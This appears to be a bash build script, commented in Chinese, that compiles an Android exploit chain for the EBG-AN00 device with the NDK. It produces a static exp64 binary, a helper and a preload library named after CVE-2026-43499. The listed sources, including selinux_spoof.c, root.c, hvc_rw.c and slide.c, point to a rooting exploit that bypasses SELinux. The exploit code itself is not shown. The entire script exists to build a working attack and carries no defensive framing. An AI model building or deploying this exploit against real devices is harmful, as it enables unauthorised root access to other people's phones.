#!/usr/bin/env bash
# lion-port (LIO/IonStack-HW 家族) -> EBG-AN00 构建
set -e
cd "$(dirname "$0")"
export MSYS_NO_PATHCONV=1
# NDK 定位：NDK=/path export 进来，或用 ANDROID_NDK_HOME，或 ~/Android/Sdk/ndk/*
NDK="${NDK:-${ANDROID_NDK_HOME:-}}"
if [ -z "${NDK}" ] || [ ! -d "${NDK}" ]; then
  for c in "$HOME"/Android/Sdk/ndk/*; do [ -d "$c" ] && NDK="$c" && break; done
fi
[ -d "${NDK:-}" ] || { echo "!! 找不到 NDK：请 export NDK=/path/to/android-ndk"; exit 1; }
echo "NDK=$NDK"
case "$(uname -s)" in
  MINGW*|MSYS*|CYGWIN*) HOST=windows-x86_64; SUF=.cmd ;;
  Darwin*)              HOST=darwin-x86_64;  SUF="" ;;
  *)                    HOST=linux-x86_64;   SUF="" ;;
esac
TC=$NDK/toolchains/llvm/prebuilt/$HOST
CC=$TC/bin/aarch64-linux-android35-clang$SUF
SR=$TC/sysroot
T=EBG-AN00
OUT=build/$T/bin
mkdir -p "$OUT" build/embed
COMMON="-O2 -g0 -Isrc -Isrc/targets/$T -DTARGET_HEADER_NAME=\"targets/$T/target.h\" \
 -Wno-unused-parameter -Wno-sign-compare -Wno-unused-function -Wformat=2 \
 -Wno-format-nonliteral -Werror=return-type"

echo "[1/3] exp64 (static)"
"$CC" $COMMON -fno-pie -pthread "src/targets/$T/exp64/main.c" "src/targets/$T/exp64/stack.c" \
  -static -o build/embed/cve_exp64_arm64 2> build/exp64.log || { echo FAIL exp64; tail -30 build/exp64.log; exit 1; }

echo "[2/3] hu (PIE)"
"$CC" $COMMON -fPIE -pie "src/targets/$T/hu.c" -Wl,-dynamic-linker,/system/bin/linker64 \
  -o build/embed/hu_arm64 2> build/hu.log || { echo FAIL hu; tail -30 build/hu.log; exit 1; }

echo "[3/3] preload -> $OUT/cve-2026-43499"
"$CC" $COMMON -fPIC \
  "src/targets/$T/main.c" "src/targets/$T/util.c" "src/targets/$T/slide.c" \
  "src/targets/$T/fops.c" "src/targets/$T/relay.c" "src/targets/$T/hvc_rw.c" \
  "src/targets/$T/selinux_spoof.c" src/vmemmap.c "src/targets/$T/api.c" \
  "src/targets/$T/exp64_blob.S" "src/targets/$T/hu_blob.S" "src/targets/$T/root.c" \
  "src/targets/$T/preload.c" -shared -o "$OUT/cve-2026-43499" -pthread -ldl 2> build/preload.log \
  || { echo FAIL preload; tail -40 build/preload.log; exit 1; }

cp -f build/embed/cve_exp64_arm64 "$OUT/cve-exp64"
cp -f build/embed/hu_arm64 "$OUT/hu"
ls -l "$OUT" | tail -5